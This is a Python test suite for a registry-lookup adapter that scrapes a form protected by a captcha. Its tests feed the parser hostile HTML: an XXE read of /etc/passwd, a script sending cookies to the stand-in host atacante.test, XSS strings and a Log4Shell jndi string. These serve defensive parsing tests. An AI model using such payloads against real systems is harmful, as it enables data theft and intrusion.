from __future__ import annotations

import json

import httpx
import pytest

from radicacion.adaptadores.registros.base import (
    ConfigRegistro,
    FuenteEmpresasHTTP,
    FuentePersonasHTTP,
    RegistroNoDisponible,
    SesionRegistro,
    html_seguro,
    nombre_valido,
    texto_de,
)
from radicacion.puertos import ResultadoVerificacion
from radicacion.transversal.resiliencia import CortaCircuitos

HOST = "registro.ejemplo.test"
URL = f"https://{HOST}/consulta"
NUMERO = "1012345678"
SITEKEY = "0x4AAAAAAA-sintetico"
FORMULARIO = f"""<html><body><form method="post">
<input type="hidden" name="csrf" value="tok-123"><div class="cf-turnstile" data-sitekey="{SITEKEY}"></div>
</form></body></html>"""
RESULTADO = """<html><body><table id="resultado"><tr><td class="tipo">CC</td>
<td class="nombres">LAURA</td><td class="apellidos">SINTÉTICA UNO</td></tr></table></body></html>"""
SIN_RESULTADO = '<html><body><p id="sin-resultados">No se encontraron registros</p></body></html>'
REG, NO_REG, NO_DISP = (ResultadoVerificacion.REGISTRADA, ResultadoVerificacion.NO_REGISTRADA,
                        ResultadoVerificacion.NO_DISPONIBLE)


class FuentePrueba(FuentePersonasHTTP):
    """Fuente de ejemplo: formulario con token y turnstile, y tabla de resultado."""
    nombre = "prueba"
    hosts = frozenset({HOST})
    tipos = frozenset({"CC", "TI"})
    usa_captcha = True

    def _consultar(self, sesion: SesionRegistro, tipo: str, numero: str):
        formulario = sesion.obtener(URL).html()
        sitekey = formulario.xpath("string(//div[@class='cf-turnstile']/@data-sitekey)")
        csrf = formulario.xpath("string(//input[@name='csrf']/@value)")
        token = self._token("turnstile", sitekey, URL)
        pagina = sesion.enviar(URL, {"tipo": tipo, "numero": numero, "csrf": csrf, "cf-turnstile-response": token})
        raiz = pagina.html()
        if raiz.xpath("//*[@id='sin-resultados']"):
            return self._no_registrada()
        fila = raiz.xpath("//table[@id='resultado']//tr")
        if not fila:
            raise self._no_reconocida(pagina)
        return self._registrada(tipo, texto_de(fila[0].xpath(".//td[@class='nombres']")),
                                texto_de(fila[0].xpath(".//td[@class='apellidos']")))


class EmpresasPrueba(FuenteEmpresasHTTP):
    nombre = "empresas_prueba"
    hosts = frozenset({HOST})

    def _consultar(self, sesion: SesionRegistro, nit: str):
        pagina = sesion.obtener(f"https://{HOST}/api/empresas/{nit}")
        if pagina.estado == 404:
            return self._no_registrada()
        datos = pagina.json()
        return self._registrada(datos.get("razonSocial"), datos.get("estado"))


class Captcha:
    def __init__(self, token: str | None = "token-sintetico") -> None:
        self.token = token
        self.pedidos: list[tuple[str, str, str]] = []

    def resolver(self, tipo_reto, sitekey, url, accion=None):
        self.pedidos.append((tipo_reto, sitekey, url))
        return self.token


class Servidor:
    def __init__(self, resultado: str = RESULTADO, estado: int = 200, tipo: str = "text/html; charset=utf-8") -> None:
        self.resultado, self.estado, self.tipo = resultado, estado, tipo
        self.solicitudes: list[httpx.Request] = []

    def __call__(self, request: httpx.Request) -> httpx.Response:
        self.solicitudes.append(request)
        if request.method == "GET":
            return httpx.Response(200, text=FORMULARIO, headers={"set-cookie": "sesion=abc; Path=/; Secure",
                                                                  "content-type": "text/html"})
        campos = dict(x.split("=", 1) for x in request.content.decode().split("&"))
        if "sesion=abc" not in request.headers.get("cookie", "") or campos.get("csrf") != "tok-123" \
                or campos.get("cf-turnstile-response") != "token-sintetico":
            return httpx.Response(403, text="<html><body>Acceso denegado</body></html>",
                                  headers={"content-type": "text/html"})
        return httpx.Response(self.estado, text=self.resultado, headers={"content-type": self.tipo})


def fuente(servidor, captcha=None, circuito=None, **cfg) -> FuentePrueba:
    return FuentePrueba(ConfigRegistro(**cfg), circuito, captcha or Captcha(), httpx.MockTransport(servidor))


def test_encontrado_con_sesion_token_y_captcha(caplog):
    servidor, captcha = Servidor(), Captcha()
    r = fuente(servidor, captcha).consultar("CC", NUMERO)
    assert (r.resultado, r.tipo, r.nombres, r.apellidos, r.fuente) == (REG, "CC", "LAURA", "SINTÉTICA UNO", "prueba")
    assert captcha.pedidos == [("turnstile", SITEKEY, URL)]
    assert [s.method for s in servidor.solicitudes] == ["GET", "POST"]
    assert servidor.solicitudes[0].headers["user-agent"].startswith("Mozilla/5.0")
    assert NUMERO not in caplog.text and "LAURA" not in caplog.text


def test_no_encontrado():
    r = fuente(Servidor(SIN_RESULTADO)).consultar("CC", NUMERO)
    assert (r.resultado, r.fuente) == (NO_REG, "prueba")


def test_tipo_que_la_fuente_no_admite_no_llama():
    servidor = Servidor()
    assert fuente(servidor).consultar("CE", "AB12345").resultado == NO_DISP and not servidor.solicitudes


@pytest.mark.parametrize("respuesta, estado", [
    ("<html><body><h1>Servicio no disponible</h1></body></html>", 503),
    ("<html><body><h1>Sitio en mantenimiento, intente más tarde</h1></body></html>", 200),
    ("<html><body><h1>Too many requests</h1></body></html>", 429),
    ("<html><body><div>Página sin la estructura esperada</div></body></html>", 200),
])
def test_mantenimiento_o_pagina_inesperada_es_no_disponible(respuesta, estado, caplog):
    r = fuente(Servidor(respuesta, estado)).consultar("CC", NUMERO)
    assert r.resultado == NO_DISP and r.nombres is None
    assert "mantenimiento" not in respuesta or "codigo=mantenimiento" in caplog.text


def test_captcha_fallido_no_consulta_ni_abre_el_circuito():
    servidor = Servidor()
    circuito = CortaCircuitos(2, 60, excepciones=(RegistroNoDisponible,), nombre="prueba")
    f = fuente(servidor, Captcha(None), circuito)
    for _ in range(4):
        assert f.consultar("CC", NUMERO).resultado == NO_DISP
    assert circuito.estado == CortaCircuitos.CERRADO
    assert all(s.method == "GET" for s in servidor.solicitudes)


def test_tiempo_agotado_y_red_caida_son_no_disponible(caplog):
    def lento(request):
        raise httpx.ReadTimeout("tiempo", request=request)

    def caido(request):
        raise httpx.ConnectError("sin conexión", request=request)

    assert fuente(lento).consultar("CC", NUMERO).resultado == NO_DISP
    assert fuente(caido).consultar("CC", NUMERO).resultado == NO_DISP
    assert "codigo=tiempo_agotado" in caplog.text and "codigo=red_ConnectError" in caplog.text


def test_circuito_abierto_no_llama_a_la_fuente():
    llamadas = []

    def caido(request):
        llamadas.append(request)
        return httpx.Response(503, text="caído")

    circuito = CortaCircuitos(2, 60, excepciones=(RegistroNoDisponible,), nombre="prueba")
    f = fuente(caido, circuito=circuito)
    for _ in range(5):
        assert f.consultar("CC", NUMERO).resultado == NO_DISP
    assert len(llamadas) == 2 and circuito.estado == CortaCircuitos.ABIERTO


@pytest.mark.parametrize("destino", ["https://otro.ejemplo.test/captura", f"http://{HOST}/consulta",
                                     "//otro.ejemplo.test/captura"])
def test_redireccion_fuera_de_la_fuente_o_sin_https_no_se_sigue(destino, caplog):
    pedidas = []

    def redirige(request):
        pedidas.append(request.url)
        return httpx.Response(302, headers={"location": destino})

    assert fuente(redirige).consultar("CC", NUMERO).resultado == NO_DISP
    assert pedidas == [httpx.URL(URL)] and "codigo=destino_no_permitido" in caplog.text


def test_redireccion_dentro_de_la_fuente_conserva_la_sesion():
    servidor = Servidor()

    def redirige(request):
        if request.url.path == "/inicio":
            return httpx.Response(302, headers={"location": "/consulta", "set-cookie": "previa=1; Path=/"})
        return servidor(request)

    class ConInicio(FuentePrueba):
        def _consultar(self, sesion, tipo, numero):
            sesion.obtener(f"https://{HOST}/inicio")
            return super()._consultar(sesion, tipo, numero)

    f = ConInicio(ConfigRegistro(), None, Captcha(), httpx.MockTransport(redirige))
    assert f.consultar("CC", NUMERO).resultado == REG
    assert "previa=1" in servidor.solicitudes[-1].headers.get("cookie", "")


def test_redirecciones_sin_fin():
    def bucle(request):
        return httpx.Response(302, headers={"location": "/consulta"})

    assert fuente(bucle, max_redirecciones=3).consultar("CC", NUMERO).resultado == NO_DISP


def test_respuesta_demasiado_grande():
    enorme = "<html><body>" + "<p>relleno</p>" * 50_000 + "</body></html>"
    assert fuente(Servidor(enorme), max_bytes=100_000).consultar("CC", NUMERO).resultado == NO_DISP


def test_html_hostil_solo_se_lee_texto_sin_ejecutar_nada():
    hostil = """<!DOCTYPE html [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<html><head><script>fetch('https://atacante.test/?c='+document.cookie)</script>
<meta http-equiv="refresh" content="0;url=https://atacante.test"><style>td{display:none}</style></head>
<body onload="alert(1)"><table id="resultado"><tr>
<td class="nombres">LAURA<script>document.write('ADMIN')</script><!-- comentario ADMIN --></td>
<td class="apellidos">SINTÉTICA <template>X</template>UNO<noscript>Y</noscript></td><td>&xxe;</td></tr></table>
<iframe src="https://atacante.test"></iframe><object data="x.swf"></object></body></html>"""
    servidor = Servidor(hostil)
    r = fuente(servidor).consultar("CC", NUMERO)
    assert (r.resultado, r.nombres) == (REG, "LAURA")
    assert r.apellidos == "SINTÉTICA UNO"
    assert all(s.url.host == HOST for s in servidor.solicitudes)


@pytest.mark.parametrize("celda", [
    "&lt;img src=x onerror=alert(1)&gt;",
    "{{7*7}} ${jndi:ldap://atacante.test/a}",
    "LAURA" + "A" * 500,
    "1012345678",
    "",
])
def test_nombre_sin_forma_de_nombre_no_se_acepta(celda):
    pagina = RESULTADO.replace("LAURA", celda).replace("SINTÉTICA UNO", "")
    assert fuente(Servidor(pagina)).consultar("CC", NUMERO).resultado == NO_DISP


def test_anidamiento_profundo_no_rompe_la_consulta():
    profundo = "<html><body>" + "<div>" * 5000 + "x" + "</div>" * 5000 + RESULTADO[12:]
    r = fuente(Servidor(profundo)).consultar("CC", NUMERO)
    assert r.resultado == NO_DISP or r.nombres == "LAURA"


def test_html_seguro_quita_scripts_y_comentarios():
    raiz = html_seguro("<html><body><p>a<script>b</script><!--c--><style>d</style>e</p></body></html>")
    assert texto_de(raiz.xpath("//p")) == "ae"
    assert nombre_valido("  María   de la  Cruz ") == "María de la Cruz" and nombre_valido("<b>") is None


def test_empresa_registrada_no_registrada_y_json_invalido():
    def api(request):
        nit = request.url.path.rsplit("/", 1)[-1]
        if nit == "860069804":
            return httpx.Response(200, json={"razonSocial": "EMPRESA SINTÉTICA A S.A.S.", "estado": " ACTIVA "})
        if nit == "800215546":
            return httpx.Response(200, text="{no es json", headers={"content-type": "application/json"})
        return httpx.Response(404, text=json.dumps({"error": "no encontrado"}))

    f = EmpresasPrueba(ConfigRegistro(), None, None, httpx.MockTransport(api))
    r = f.consultar("860069804")
    assert (r.resultado, r.razon_social, r.estado, r.fuente) == (REG, "EMPRESA SINTÉTICA A S.A.S.", "activa",
                                                                 "empresas_prueba")
    assert f.consultar("899999999").resultado == NO_REG
    assert f.consultar("800215546").resultado == NO_DISP


def test_sin_captcha_configurado_la_fuente_que_lo_usa_no_esta_disponible():
    f = FuentePrueba(ConfigRegistro(), None, None, httpx.MockTransport(Servidor()))
    assert f.consultar("CC", NUMERO).resultado == NO_DISP
